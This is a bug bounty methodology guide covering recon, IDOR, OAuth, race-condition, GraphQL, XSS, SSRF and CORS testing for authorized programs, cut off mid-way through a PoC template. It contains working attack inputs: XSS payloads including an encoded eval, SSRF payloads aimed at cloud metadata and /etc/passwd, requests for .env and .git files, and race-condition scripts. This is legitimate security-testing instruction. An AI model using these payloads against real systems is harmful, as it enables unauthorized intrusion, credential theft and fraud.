# THE MASTER BUG BOUNTY METHODOLOGY
### By Parth | Version 2.1 | 2026
### Synthesized from: jhaddix/TBHM · HuntBook 2026 · NahamSec · Bugcrowd · Real Paid Disclosures

---

> **The Iron Law:** Automation finds candidates. Manual testing finds vulnerabilities. Always verify with two accounts before claiming anything.

---

## TABLE OF CONTENTS
1. [Core Philosophy](#1-core-philosophy)
2. [Tech Stack](#2-full-tech-stack)
3. [Skills Index](#3-skills-index-by-vulnerability-type)
4. [Phase 0 — Target Selection & Intelligence](#phase-0--target-selection--intelligence)
5. [Phase 1 — Passive Recon (AUTO)](#phase-1--passive-recon)
6. [Phase 2 — Active Enumeration (AUTO + MANUAL)](#phase-2--active-enumeration)
7. [Phase 3 — Application Mapping (MANUAL)](#phase-3--application-mapping)
8. [Phase 4 — Vulnerability Discovery (MANUAL-FIRST)](#phase-4--vulnerability-discovery)
9. [Phase 5 — Exploitation & Chaining (MANUAL)](#phase-5--exploitation--chaining)
10. [Phase 6 — Proof of Concept (MANUAL)](#phase-6--proof-of-concept)
11. [Phase 7 — Reporting (MANUAL)](#phase-7--reporting)
12. [VDP Profiles — Per-Company Workflows](#vdp-profiles)
13. [Scope Management](#scope-management)
14. [Validation Rules](#validation-rules)

---

## 1. CORE PHILOSOPHY

```
┌─────────────────────────────────────────────────────────┐
│  RECON           → Surface discovery (AUTO)             │
│  MAPPING         → Understanding (MANUAL)               │
│  DISCOVERY       → Candidate generation (AUTO)          │
│  VERIFICATION    → Proof of impact (MANUAL, ALWAYS)     │
│  CHAINING        → Impact multiplication (MANUAL)       │
│  REPORTING       → Professional documentation (MANUAL)  │
└─────────────────────────────────────────────────────────┘
```

**Three Sources of Edge (NahamSec):**
1. **Product expertise** — Know the target better than its developers
2. **Unique methodology** — Don't do what 10,000 other hunters do
3. **Deep manual testing** — Automation finds the surface; you find the bugs

**The Two-Account Rule (jhaddix):**
- Account A = Attacker (you)
- Account B = Victim (second test account)
- Any finding must demonstrate: "A can access/modify/delete B's data"
- A 200 response on YOUR OWN data is NOT a vulnerability

**The Chaining Principle (Real Disclosures):**
- Single bug = $200–$2,000
- Chained bugs = $5,000–$22,500+
- Always ask: "What does this bug ENABLE when combined with something else?"

---

## 2. FULL TECH STACK

### Core (Always Active)
| Tool | Purpose | When to Use |
|------|---------|-------------|
| **Burp Suite** (Community/Pro) | HTTP proxy, manual testing | Every session |
| **Autorize** (Burp extension) | Authorization testing | Auth/IDOR testing |
| **Param Miner** (Burp extension) | Hidden parameter discovery | Every target |
| **JS Miner** (Burp extension) | JavaScript secret extraction | Always enabled |
| **Logger++** (Burp extension) | Request logging | Always enabled |
| **Turbo Intruder** (Burp extension) | Race conditions | Race condition testing |
| **Repeater** (Burp) | Manual request replay | Manual testing |
| **Comparer** (Burp) | Response diffing | Auth comparison |

### Recon Stack (Passive)
| Tool | Purpose | Install |
|------|---------|---------|
| **crt.sh** | Certificate transparency | Browser/curl (no install) |
| **subfinder** | Subdomain enumeration | `go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest` |
| **amass** | Deep subdomain enum | `go install github.com/owasp-amass/amass/v4/...@master` |
| **assetfinder** | Quick subdomain discovery | `go install github.com/tomnomnom/assetfinder@latest` |
| **SecurityTrails** | Historical DNS data | Browser (free tier) |
| **Shodan** | Internet-wide scanning | Browser + API |
| **Wayback Machine** | Historical endpoints | Browser/curl |
| **gau** | Get all URLs (Wayback+Common Crawl) | `go install github.com/lc/gau/v2/cmd/gau@latest` |
| **github-subdomains** | GitHub subdomain discovery | `go install github.com/gwen001/github-subdomains@latest` |

### Active Enumeration Stack
| Tool | Purpose | Install |
|------|---------|---------|
| **httpx** | HTTP probing (follow redirects correctly) | `go install github.com/projectdiscovery/httpx/cmd/httpx@latest` |
| **dnsx** | DNS resolution at scale | `go install github.com/projectdiscovery/dnsx/cmd/dnsx@latest` |
| **naabu** | Port scanning | `go install github.com/projectdiscovery/naabu/v2/cmd/naabu@latest` |
| **ffuf** | Web fuzzing (directories, params) | `go install github.com/ffuf/ffuf/v2@latest` |
| **feroxbuster** | Content discovery | `cargo install feroxbuster` |

### Vulnerability-Specific Stack
| Tool | Purpose | Vulnerability |
|------|---------|--------------|
| **Nuclei** | Template-based scanning | Misconfigs, exposures |
| **dalfox** | XSS scanning | XSS discovery |
| **sqlmap** | SQL injection | SQLi |
| **gf** | Pattern matching in URLs | Parameter hunting |
| **LinkFinder** | JS endpoint extraction | JS analysis |
| **trufflehog** | Secret scanning | Credentials in code/JS |
| **clairvoyance** | GraphQL schema recovery | GraphQL targets |
| **GraphQL Voyager** | GraphQL schema visualization | GraphQL targets |
| **jwt_tool** | JWT testing | JWT-based auth |
| **Postman** | API testing | API endpoints |
| **SSRFire** | SSRF testing | SSRF discovery |

### HexStrike MCP Tools (via localhost:8888)
| Tool | Purpose | When |
|------|---------|------|
| `crt_sh` | Certificate transparency lookup | Phase 1 enumeration |
| `http_probe` | Live host detection | Phase 2 probing |
| `dns_lookup` | DNS resolution | Phase 1/2 |

### Zed Agent Orchestration
- **Role:** Coordinates all phases, calls skills, analyzes output, guides decisions
- **Skills invoked:** See Skills Index below
- **How to invoke:** Ask agent directly in Zed with `/` skill or describe the task

---

## 3. SKILLS INDEX BY VULNERABILITY TYPE

> When you find a vulnerability TYPE, invoke these skills for step-by-step guidance.
> Skills live at: `~/.agents/skills/cybersecurity/skills/`

### IDOR / Broken Object Level Authorization
```
exploiting-idor-vulnerabilities
testing-api-for-broken-object-level-authorization
detecting-broken-object-property-level-authorization
detecting-api-enumeration-attacks
exploiting-excessive-data-exposure-in-api
```

### Authentication / ATO
```
testing-api-authentication-weaknesses
testing-oauth2-implementation-flaws
exploiting-oauth-misconfiguration
performing-oauth-scope-minimization-review
testing-for-json-web-token-vulnerabilities
testing-jwt-token-security
performing-jwt-none-algorithm-attack
exploiting-jwt-algorithm-confusion-attack
bypassing-authentication-with-forced-browsing
```

### Business Logic / Access Control
```
testing-for-business-logic-vulnerabilities
testing-for-broken-access-control
exploiting-broken-function-level-authorization
exploiting-mass-assignment-in-rest-apis
performing-http-parameter-pollution-attack
exploiting-race-condition-vulnerabilities
```

### GraphQL
```
performing-graphql-security-assessment
performing-graphql-introspection-attack
performing-graphql-depth-limit-attack
```

### XSS
```
testing-for-xss-vulnerabilities
testing-for-xss-vulnerabilities-with-burpsuite
performing-content-security-policy-bypass
performing-web-application-firewall-bypass
```

### SSRF
```
exploiting-server-side-request-forgery
performing-blind-ssrf-exploitation
performing-ssrf-vulnerability-exploitation
```

### Injection
```
exploiting-sql-injection-vulnerabilities
exploiting-sql-injection-with-sqlmap
exploiting-nosql-injection-vulnerabilities
exploiting-api-injection-vulnerabilities
exploiting-template-injection-vulnerabilities
```

### API Security (General)
```
conducting-api-security-testing
testing-api-security-with-owasp-top-10
performing-api-security-testing-with-postman
performing-api-inventory-and-discovery
detecting-shadow-api-endpoints
```

### CORS / Headers
```
testing-cors-misconfiguration
performing-security-headers-audit
```

### Subdomain / Recon
```
performing-subdomain-enumeration-with-subfinder
conducting-external-reconnaissance-with-osint
performing-open-source-intelligence-gathering
analyzing-tls-certificate-transparency-logs
performing-dns-enumeration-and-zone-transfer
```

### Web App General
```
performing-web-application-penetration-test
performing-web-application-vulnerability-triage
performing-clickjacking-attack-test
testing-for-host-header-injection
testing-for-open-redirect-vulnerabilities
testing-for-sensitive-data-exposure
exploiting-http-request-smuggling
performing-web-cache-poisoning-attack
performing-web-cache-deception-attack
exploiting-websocket-vulnerabilities
```

### Source Code / Secrets
```
detecting-aws-credential-exposure-with-trufflehog
implementing-secret-scanning-with-gitleaks
implementing-secrets-scanning-in-ci-cd
```

### Mobile
```
conducting-mobile-app-penetration-test
performing-ios-app-security-assessment
performing-android-app-static-analysis-with-mobsf
intercepting-mobile-traffic-with-burpsuite
performing-mobile-app-certificate-pinning-bypass
```

---

## PHASE 0 — TARGET SELECTION & INTELLIGENCE
### ⏱ Time: 30–60 min | Mode: MANUAL

> "Know the product better than its developers." — NahamSec

### 0.1 Program Selection Framework

Score programs on:
```
Product familiarity:   5 = power user  →  1 = never used
Scope breadth:         5 = wide        →  1 = single asset
Payout potential:      5 = $25K max    →  1 = swag only
Competition density:   5 = exclusive   →  1 = highly public
Asset complexity:      5 = APIs + apps →  1 = static site
```
**Target programs scoring 15+**

### 0.2 Scope Classification (Always First) [MANUAL]

Before ANY testing:
```
READ: Full scope CSV/JSON
MAP:  Core (max payout) vs Non-Core vs Out-of-Scope
BUILD: scope.txt, excludes.txt, high_value_targets.txt
```

**Universal scope file structure:**
```
BugBounty/
└── {company}/
    ├── scope.txt          # In-scope targets
    ├── excludes.txt       # NEVER touch these
    ├── high_value.txt     # Core, max bounty assets
    └── notes.md           # Company-specific observations
```

### 0.3 Business Logic Intelligence [MANUAL — 20–40 min]

Answer these before touching the target:
```
□ What does this product DO? (core value proposition)
□ Who are the user types? (admin, user, guest, partner)
□ What are the trust boundaries? (who can do what)
□ What is the PRIMARY data flow? (auth → action → response)
□ What are the HIGHEST VALUE actions? (payments, admin, auth)
□ What has PREVIOUSLY been paid out? (read public disclosures)
□ What does their TECH STACK look like? (React, Rails, GraphQL?)
```

### 0.4 Past Disclosure Research [MANUAL — 20 min]

```
# Search HackerOne hacktivity for the company
https://hackerone.com/hacktivity?filter=type%3Apublic&querystring={company}

# Search for writeups
site:medium.com "{company}" bug bounty
site:infosecwriteups.com "{company}"
"{company}" site:hackerone.com report

# Record patterns you see paid out
→ What vulnerability TYPES paid?
→ What ENDPOINTS were affected?
→ What was the CHAIN that escalated severity?
```

### 0.5 Attack Vector Selection [MANUAL DECISION]

Pick ONE before starting. Don't scatter.

**Decision tree:**
```
Target has GraphQL? → Test GraphQL IDOR + schema exposure first
Target has OAuth?   → Test OAuth state, redirect, token scope
Target has user roles? → Test privilege escalation + IDOR
Target has file uploads? → Test upload bypass + stored XSS
Target has payments? → Test race conditions + price manipulation
Target is new (<6mo)? → Test everything, lower competition
```

---

## PHASE 1 — PASSIVE RECON
### ⏱ Time: 1–2 hrs | Mode: AUTO (with MANUAL review)

> Zero interaction with target servers. OSINT only.

### 1.1 Subdomain Enumeration [AUTO]

```bash
# Method 1: Certificate Transparency (always works, no tools needed)
curl -s "https://crt.sh/?q=%.{TARGET}.com&output=json" | \
  python -c "import sys,json; [print(e['name_value']) for e in json.load(sys.stdin)]" | \
  grep -v '^\*\.' | sort -u > subs_crt.txt

# Method 2: If Go tools installed (faster, more sources)
subfinder -d {TARGET}.com -silent -all -recursive -o subs_subfinder.txt
amass enum -passive -d {TARGET}.com -o subs_amass.txt
assetfinder --subs-only {TARGET}.com > subs_assetfinder.txt

# Merge and deduplicate
cat subs_*.txt | sort -u > all_subs.txt
wc -l all_subs.txt

# Filter to scope
grep -E "({target}|{other-scope-roots})" all_subs.txt | \
  grep -vE "(exclude1|exclude2|cdn|email|livechat)" > inscope_subs.txt
```

**👁️ MANUAL REVIEW:** Look for:
- Subdomains with names like `dev-`, `staging-`, `test-`, `api-`, `internal-`
- Anything that looks like a different product/acquisition
- Numbers in subdomains (might be versioned APIs)

### 1.2 GitHub Intelligence [MANUAL — 30 min]

```
# Search queries (browser):
org:{TARGET} "api_key" OR "secret_key" OR "access_token"
org:{TARGET} filename:.env
org:{TARGET} graphql mutation
org:{TARGET} "internal" endpoint OR API
org:{TARGET} TODO security
org:{TARGET} "password" OR "credential"
"{target}.com" "api" extension:js
```

**Look for:**
- Hardcoded credentials
- Undocumented internal API endpoints
- GraphQL mutation names (test them for IDOR)
- Webhook secret patterns
- AWS/GCP keys

### 1.3 Wayback Machine / Historical Endpoints [AUTO]

```bash
# Fetch historical URLs
for domain in $(cat high_value.txt); do
  echo "Fetching wayback for $domain..."
  curl -s "https://web.archive.org/cdx/search/cdx?url=${domain}/*&matchType=domain&output=json&fl=original&collapse=urlkey&limit=10000" | \
    python -c "import sys,json; [print(line[0]) for line in json.load(sys.stdin)[1:]]" >> wayback_urls.txt
done

# If gau is installed:
cat inscope_subs.txt | gau --threads 5 >> wayback_urls.txt

# Extract unique paths
cat wayback_urls.txt | grep -oP '(?<=https?://[^/]+)(/[^?#]*)' | sort -u > discovered_paths.txt
```

**👁️ MANUAL REVIEW of paths:**
- Any path with IDs → IDOR candidate
- `/admin/`, `/internal/`, `/debug/` → auth bypass candidate
- `/api/v1/`, `/api/v2/` → versioned API (old versions may have weaker auth)
- `/graphql` → GraphQL target
- `.env`, `.git`, `.backup` → info disclosure

### 1.4 Technology Fingerprinting [AUTO]

```bash
# Use httpx for proper tech fingerprint (don't follow redirects naively)
cat inscope_subs.txt | httpx -silent -status-code -tech-detect -title -follow-redirects -o httpx_results.txt

# Review output format:
# [STATUS] [TECHNOLOGY] [TITLE] URL
```

---

## PHASE 2 — ACTIVE ENUMERATION
### ⏱ Time: 1–2 hrs | Mode: AUTO + MANUAL

> You touch target servers now. Rate limit yourself. Be professional.

### 2.1 Live Host Detection [AUTO]

```bash
# CRITICAL: Use allow_redirects=False to detect ACTUAL status, not redirect destination
python3 - <<'EOF'
import requests, sys
requests.packages.urllib3.disable_warnings()

with open('inscope_subs.txt') as f:
    subs = [l.strip() for l in f if l.strip()]

live = []
for sub in subs:
    for scheme in ['https', 'http']:
        url = f"{scheme}://{sub}"
        try:
            r = requests.head(url, timeout=4, verify=False,
                            allow_redirects=False)  # ← CRITICAL
            print(f"[{r.status_code}] {url} → {r.headers.get('Location','')[:60]}")
            if r.status_code < 500:
                live.append(url)
            break
        except: pass

with open('live_hosts.txt', 'w') as f:
    f.write('\n'.join(live))
print(f"\n[+] {len(live)} live hosts")
EOF
```

> ⚠️ **HTTP 301 ≠ ACCESSIBLE CONTENT** — learned the hard way. Always check raw response first.

### 2.2 Port Scanning (Selected Targets) [AUTO]

```bash
# Only run on high-value targets, not mass scanning
naabu -l high_value.txt -p 80,443,8080,8443,3000,4000,5000,8000,9000 \
  -rate 100 -timeout 3 -o ports.txt

# Interesting ports to investigate manually:
# 8080, 8443 → alternate web servers
# 3000, 4000 → dev/staging servers
# 9200 → Elasticsearch (often unauthenticated)
```

### 2.3 Content Discovery [AUTO → MANUAL]

```bash
# Directory fuzzing on high-value targets
ffuf -u https://{TARGET}/FUZZ \
  -w /path/to/SecLists/Discovery/Web-Content/raft-medium-directories.txt \
  -mc 200,201,301,302,401,403 \
  -fc 404 \
  -rate 50 \
  -o ffuf_results.json

# Focus on interesting responses:
# 401/403 → might be bypassable
# 200 on /admin → investigate immediately
# Anything unexpected
```

**👁️ MANUAL DECISION:** For every non-404 response:
- What is the page? What does it do?
- Is authentication enforced here?
- Is this in scope?

### 2.4 JavaScript Analysis [AUTO + MANUAL]

```bash
# Extract JS files from live hosts
cat live_hosts.txt | while read url; do
  curl -s "$url" | grep -oP 'src="[^"]*\.js[^"]*"' | grep -oP '"[^"]*"' | tr -d '"'
done | sort -u > js_files.txt

# Extract endpoints from JS
cat js_files.txt | while read js; do
  python3 LinkFinder.py -i "$js" -o cli 2>/dev/null
done > js_endpoints.txt

# Scan for secrets
trufflehog filesystem --directory=. --json > secrets.json 2>/dev/null
```

**Custom X- Header Mining [AUTO → MANUAL]:**
```bash
# Step 1: Download all JS files from the target
mkdir -p js_dump
cat js_files.txt | while read url; do
  filename=$(echo "$url" | md5sum | cut -d' ' -f1).js
  curl -s "$url" -o "js_dump/$filename"
done

# Step 2: Extract custom X- headers from all JS files
# These are often undocumented auth/routing mechanisms in JS comments/code
grep -rhoP 'X-[A-Za-z0-9_-]{3,50}' js_dump/ | sort | uniq -c | sort -rn | head -40

# Step 3: Extract string literals that look like custom header names
grep -rhoP '"X-[A-Za-z0-9_-]+"' js_dump/ | sort -u
grep -rhoP "'X-[A-Za-z0-9_-]+'" js_dump/ | sort -u

# Step 4: Extract comments that mention headers (often documents internal headers)
grep -rhoP '/\*.*?X-[A-Za-z0-9_-]+.*?\*/' js_dump/ --include='*.js'
grep -rhoP '//.*X-[A-Za-z0-9_-]+.*' js_dump/

# Step 5: Look for header-building patterns (fetch/axios with custom headers)
grep -rhoP "headers:\s*\{[^}]{0,300}\}" js_dump/ | grep -i 'X-'
```

**👁️ MANUAL REVIEW — High-value custom headers to investigate:**
```
X-Admin-Token          → May bypass authorization if sent with arbitrary value
X-Internal-Request     → May disable auth checks for "internal" traffic
X-Forwarded-For        → May unlock admin UI when set to 127.0.0.1
X-Custom-Auth          → May be an alternate auth path with weaker validation
X-Debug-Mode           → May enable verbose error output or debug endpoints
X-Api-Version          → May let you downgrade to older, less secure API version
X-User-Id / X-Account  → May allow impersonation if not validated server-side
X-Bypass-Cache         → Routing hint; may expose internal routing logic

FOR EACH INTERESTING HEADER FOUND:
1. Add it to a Burp request with a test value
2. Compare response WITH vs WITHOUT the header
3. Try values: true, 1, admin, 127.0.0.1, null, {}
4. If response changes → investigate what it unlocks
```

**👁️ MANUAL REVIEW:** Open interesting JS files in browser dev tools:
- Search for: `api`, `endpoint`, `url`, `fetch`, `axios`, `/v1/`, `/graphql`
- Look for: hardcoded tokens, API keys, internal URLs
- Note: GraphQL query/mutation names → test for IDOR

---

## PHASE 3 — APPLICATION MAPPING
### ⏱ Time: 30–60 min per target | Mode: MANUAL

> Think like the developer who built this. Use the product as intended first.

### 3.1 Environment Setup [MANUAL — One-time per target]

```
□ Create test account (if needed: Account A + Account B)
□ Install Burp Suite CA cert in browser
□ Set browser proxy to 127.0.0.1:8080
□ Configure Burp scope to target domains
□ Enable Autorize with Account B's session
□ Enable Logger++ for all requests
□ Open target in browser
□ Note: cookies set, headers sent, auth mechanisms used
```

### 3.2 Feature Walkthrough [MANUAL — 30–45 min]

Walk through EVERY feature systematically:
```
For each feature:
1. What does this feature DO?
2. What data does it SEND? (IDs, user data, tokens)
3. What data does it RETURN? (could this leak other users' data?)
4. What permissions does it REQUIRE? (is this enforced?)
5. Is there a difference between what you SEND and what you GET?
6. What happens if you send UNEXPECTED values? (negative, null, other user's ID)
```

**High-value features to focus on:**
```
Authentication:     login, logout, password reset, email change, MFA setup
Authorization:      role changes, permission grants, account linking
Data Access:        profile, orders, history, invoices, messages
Payments:           checkout, refunds, subscriptions, billing
Administrative:     user management, settings, configurations
File Handling:      upload, download, share, export
API Endpoints:      any endpoint returning user-specific data
```

### 3.3 Burp Autorize Walkthrough [AUTO + MANUAL]

```
1. Log in as Account B → copy session cookie to Autorize
2. Browse as Account A → Autorize auto-replays every request as Account B
3. Look for: green highlight (IDOR exists!) in Autorize panel
4. For each green item: manually verify the response contains REAL data

⚠️ Autorize false positives: a 200 with the same error message = not an IDOR
✅ True positive: a 200 with Account A's specific data when logged in as B
```

---

## PHASE 4 — VULNERABILITY DISCOVERY
### ⏱ Time: Variable | Mode: MANUAL-FIRST

> Invoke cybersecurity skills using Zed agent. Pick ONE vulnerability type per session.

### 4.1 IDOR / Broken Object Level Authorization

**Skill to invoke:**
```
exploiting-idor-vulnerabilities
testing-api-for-broken-object-level-authorization
```

**Manual testing process:**
```
1. Create resource as Account A → note the ID
   Example: POST /api/orders → {"id": "12345"}

2. Log in as Account B

3. Try accessing Account A's resource:
   GET /api/orders/12345

4. Try HTTP method variations:
   OPTIONS /api/orders/12345  → if returns user data = IDOR (real paid bug!)
   PUT /api/orders/12345      → can you modify someone else's order?
   DELETE /api/orders/12345   → can you delete someone else's resource?

5. Try ID transformations:
   Integer: 12345 → try 12344, 12346, 1, 0
   GUID: try another user's GUID
   Hash: decode + increment if possible
```

**GraphQL IDOR:**
```graphql
# Test each query with victim's ID
query { order(id: "VICTIM_ID") { email totalPrice } }
query { customer(id: "VICTIM_ID") { email phone } }
query { invoice(id: "VICTIM_ID") { amount date } }
```

**Nuclei for automated IDOR pattern detection:**
```bash
nuclei -l live_hosts.txt -tags "idor" -severity medium,high,critical -rl 5
```

### 4.2 Authentication & ATO Testing

**Skills to invoke:**
```
testing-oauth2-implementation-flaws
exploiting-oauth-misconfiguration
bypassing-authentication-with-forced-browsing
```

**A) Session management (jhaddix pattern):**
```
□ Session cookie invalidated on logout?
  → Log out → import old cookies → revisit auth page
  → If still logged in: session not invalidated = bug ($500 pattern)

□ New session cookie on login?
  → Note cookie value → log out → log in again → compare
  → If same: predictable/reusable session = bug

□ SSO session handling?
  → Log in via Google/Facebook SSO → export cookies
  → Log out → import cookies in new browser
  → If still authenticated = SSO session fixation bug
```

**B) OAuth state parameter:**
```
1. Start OAuth flow → capture request in Burp
2. Copy the state= parameter value
3. Test:
   - Remove state entirely → does flow still complete?
   - Use a known-bad state value
   - Use a state from a previous session (replay)
4. If state is not validated: CSRF on OAuth = ATO vector
```

**C) Password reset flow:**
```
1. Request password reset for Account A → note the token
2. Check: token expiry (does it expire in reasonable time?)
3. Check: token entropy (is it guessable?)
4. Check: used token still valid? (POST /reset with old token)
5. Check: account enumeration (different error for valid/invalid email?)
```

**D) Email change without verification (Shopify $22,500 pattern):**
```
1. Find endpoint that updates email
2. Change email to victim@test.com
3. Check: was verification email sent to victim?
4. If NO verification required → auth chain exploit opportunity
```

**E) Referer Header Token Leakage [MANUAL — often overlooked]:**
```
WHY: After a successful OAuth flow, the landing page contains the
authorization code or session token in the URL. If that page has
outbound links (help docs, social share buttons, analytics scripts),
the browser sends the FULL current URL in the Referer header —
leaking your auth code or token to a third-party server.

HOW:
1. Complete OAuth login flow → land on the authenticated post-auth page
   (e.g., /auth/callback?code=ABC123&state=XYZ)
2. While on this page, click any outbound link:
   - Help/documentation links
   - Social sharing buttons (Tweet, Share, etc.)
   - Status page links
   - Any embedded third-party widget
3. In Burp, capture the outbound request
4. Check: does the request Referer header contain:
   - The OAuth code= parameter?
   - A session token in the URL?
   - Any authentication parameter?
5. If YES → Referer header leaks auth token to third party = ATO vector

TO TEST IN BURP:
→ Proxy → HTTP history → filter by domain (NOT your target)
→ Look for requests FROM your target page TO external domains
→ Check Referer header in those requests

SEVERITY:
→ Token in Referer to analytics/CDN = MEDIUM (logged, not live exploitable)
→ Token in Referer to attacker-controlled resource = HIGH (attacker can
   extract from their server logs and replay the token)

MITIGATION CHECK:
→ Does the page use <meta name="referrer" content="no-referrer">?
→ Does the page use Referrer-Policy: no-referrer HTTP header?
→ If YES: not vulnerable. If NO: potentially vulnerable.
```

### 4.3 Business Logic Testing

**Skill to invoke:**
```
testing-for-business-logic-vulnerabilities
exploiting-race-condition-vulnerabilities
```

**Price/discount manipulation:**
```bash
# Intercept checkout request in Burp
# Modify price parameter: "price": 100 → "price": -100 (negative!)
# Modify quantity: "quantity": 1 → "quantity": -1
# Apply multiple discount codes (race condition via Turbo Intruder)
```

**Race conditions (Turbo Intruder — HTTP/1.1 last-byte sync):**
```python
# Turbo Intruder script (classic last-byte sync, good for HTTP/1.1):
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=30,
                          requestsPerConnection=30,
                          pipeline=False)
    for i in range(30):
        engine.queue(target.req, target.baseInput, gate='race1')
    engine.openGate('race1')

def handleResponse(req, interesting):
    if req.status != 404:
        table.add(req)
```

**HTTP/2 Single-Packet Attack (modern, defeats network jitter):**
```
WHY: HTTP/1.1 race conditions fail due to network jitter — small timing
differences in TCP routing mean requests don't actually arrive simultaneously.
HTTP/2 single-packet attack sends ALL requests inside ONE TCP frame,
so the server receives and processes them at the exact same microsecond.

HOW (Burp Suite Pro — Repeater group):
1. Create 20-30 identical requests in Burp Repeater
2. Group them: select all → right-click → "Add to group"
3. Send mode: "Send group in parallel (single-packet attack)"
   (Burp handles HTTP/2 framing automatically)
4. Observe: do any succeed despite per-user rate limiting?

HOW (Turbo Intruder — HTTP/2 mode):
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,      # ← single connection
        engine=Engine.BURP2,          # ← force HTTP/2
        requestsPerConnection=30,
        pipeline=False
    )
    for i in range(30):
        engine.queue(target.req, target.baseInput, gate='race1')
    engine.openGate('race1')

def handleResponse(req, interesting):
    if req.status != 404:
        table.add(req)

WARM-UP STEP (critical — prevents false negatives):
Before sending race requests, send 1-2 dummy requests to the same
endpoint to warm up the TCP connection and TLS handshake.
Cold connections have extra latency that defeats timing attacks.

HIGH-VALUE TARGETS for this technique:
→ Discount code redemption (apply once-only code 30x simultaneously)
→ Referral bonus systems (claim same bonus multiple times)
→ Gift card redemption (single-use → multi-use)
→ Payment processing (charge same card once, get item 30x)
→ Rate-limited API endpoints (one request per second → bypass)

SIGNATURE OF SUCCESSFUL RACE:
→ Multiple 200 responses where only 1 should succeed
→ Same unique ID appearing in multiple responses
→ Balance/credit increases more than expected
```

**Step manipulation:**
```
Multi-step processes (checkout, onboarding):
1. Complete Step 1 → capture Step 2 URL
2. Visit Step 3 URL directly without completing Step 2
3. Can you skip required steps?
```

### 4.4 GraphQL Security Testing

**Skills to invoke:**
```
performing-graphql-security-assessment
performing-graphql-introspection-attack
```

**Introspection:**
```bash
curl -s -X POST https://{TARGET}/api/graphql \
  -H "Content-Type: application/json" \
  -d '{"query": "{__schema{types{name fields{name}}}}"}' | python -m json.tool

# If introspection disabled, use clairvoyance:
python -m clairvoyance -u https://{TARGET}/api/graphql \
  -H "Cookie: YOUR_SESSION" -o schema.json
```

**Authorization testing on GraphQL:**
```graphql
# Test as lower-privilege user (Account B):
mutation {
  updateUserRole(userId: "admin", role: "admin") { success }
}

query {
  adminDashboard { users { email } }
}
```

**Batch/DoS protection:**
```graphql
# Test for batching (potential DoS / rate limit bypass):
[
  {"query": "query { user(id: 1) { email } }"},
  {"query": "query { user(id: 2) { email } }"},
  ... (100 queries)
]
```

### 4.5 XSS Testing

**Skills to invoke:**
```
testing-for-xss-vulnerabilities-with-burpsuite
performing-content-security-policy-bypass
```

```bash
# Automated: dalfox for reflected XSS
cat discovered_paths.txt | grep '=' | dalfox pipe -o xss_results.txt

# Manual in Burp:
# 1. Find reflected input parameters
# 2. Test CSP policy first:
curl -I https://{TARGET} | grep -i "content-security-policy"

# 3. Test in browser with increasing payload complexity:
# Start: "><script>alert(1)</script>
# CSP bypass: <img src=x onerror=eval(atob('YWxlcnQoMSk='))>
```

**For stored XSS:**
```
→ Any user-controlled input that gets STORED and DISPLAYED to other users
→ Focus: admin panels, profile fields, product descriptions, comments
→ Test: profile picture alt text, merchant store name, product title
→ Impact: admin XSS = account takeover
```

### 4.6 SSRF Testing

**Skills to invoke:**
```
exploiting-server-side-request-forgery
performing-blind-ssrf-exploitation
```

```bash
# Find SSRF candidates: any URL parameter
cat discovered_paths.txt | gf ssrf | sort -u

# Test with Burp Collaborator or interactsh:
interactsh-client &  # get your URL: xxxx.interact.sh

# Payloads to test:
url=http://xxxx.interact.sh/ssrf-test
url=http://169.254.169.254/latest/meta-data/  # AWS metadata
url=http://metadata.google.internal/          # GCP metadata
url=http://localhost:80/admin                 # Internal admin
url=file:///etc/passwd                        # LFI via SSRF
```

### 4.7 Information Disclosure / Source Code

**Skills to invoke:**
```
detecting-aws-credential-exposure-with-trufflehog
testing-for-sensitive-data-exposure
```

```bash
# Scan target's public GitHub repos
trufflehog github --org={TARGET} --json > github_secrets.json

# Check for exposed source:
curl -s https://{TARGET}/.git/config
curl -s https://{TARGET}/.env
curl -s https://{TARGET}/robots.txt | grep -i disallow

# Check for exposed APIs:
curl -s https://{TARGET}/swagger.json
curl -s https://{TARGET}/api-docs
curl -s https://{TARGET}/openapi.json
```

### 4.8 CORS Testing (with Credentials)

**Skill to invoke:**
```
testing-cors-misconfiguration
```

```python
# CRITICAL: Test with REAL session cookies from Burp
import requests
session = requests.Session()
session.cookies.update({'session': 'YOUR_BURP_SESSION_COOKIE'})

origins = [
    "https://attacker.com",
    "null",
    f"https://{TARGET}.com.attacker.com",  # subdomain prefix trick
]

for origin in origins:
    r = session.get(f"https://{TARGET}", headers={"Origin": origin})
    acao = r.headers.get("Access-Control-Allow-Origin")
    acac = r.headers.get("Access-Control-Allow-Credentials")
    if acao and (acao == "*" or acao == origin):
        print(f"POTENTIAL CORS: {origin} → ACAO: {acao}, ACAC: {acac}")
```

**CORS is only HIGH/CRITICAL if:**
- `ACAO` reflects attacker origin AND `ACAC: true`
- You can steal session data in a PoC

---

## PHASE 5 — EXPLOITATION & CHAINING
### ⏱ Time: Variable | Mode: MANUAL

> This is where reports go from $500 to $22,500.

### 5.1 The Chaining Framework

```
For every bug found, ask:
"What does this enable?"

Low info disclosure → Does this help me enumerate users?
Session not invalidated → Can I access specific data after logout?
IDOR (read-only) → Can I chain to account takeover?
Email change (unverified) → Can I chain to Shopify ID trust flaw?
OAuth state bypass → Can I install malicious apps on victim stores?
```

**Proven chains (from real disclosures):**
```
Email change (no verify) + Identity trust flaw = ATO ($22,500)
IDOR (email) + Password reset (email-based) = ATO
OAuth CSRF + App install = Malicious app on merchant store
Session not invalidated + SSO = Session reuse attack
Subdomain takeover + XSS = Cookie theft from main domain
```

### 5.2 Impact Escalation

```
For every vulnerability, maximize:
→ IDOR (read): Can I also WRITE/DELETE?
→ XSS (reflected): Can I make it STORED?
→ Info disclosure: Does this reveal credentials/tokens?
→ Auth bypass (one endpoint): What else is accessible?
→ Rate limit bypass: What sensitive action does this enable?
```

### 5.3 Two-Account Verification [ALWAYS REQUIRED]

```
Before writing PoC:
□ Reproduced with Account A as attacker, Account B as victim
□ Account B is a DIFFERENT user than Account A
□ Verified Account B's data is exposed (not just a 200 response)
□ Tested from a clean browser session (no shared cookies)
□ Confirmed in-scope target
□ Documented the exact request/response pair
```

---

## PHASE 6 — PROOF OF CONCEPT
### ⏱ Time: 30–60 min | Mode: MANUAL

> A PoC that Shopify can reproduce in 60 seconds = faster triage = higher bounty.

### 6.1 PoC Standard Template

```markdown
## Vulnerability Type
[IDOR / ATO / XSS / SSRF / etc.]

## Summary
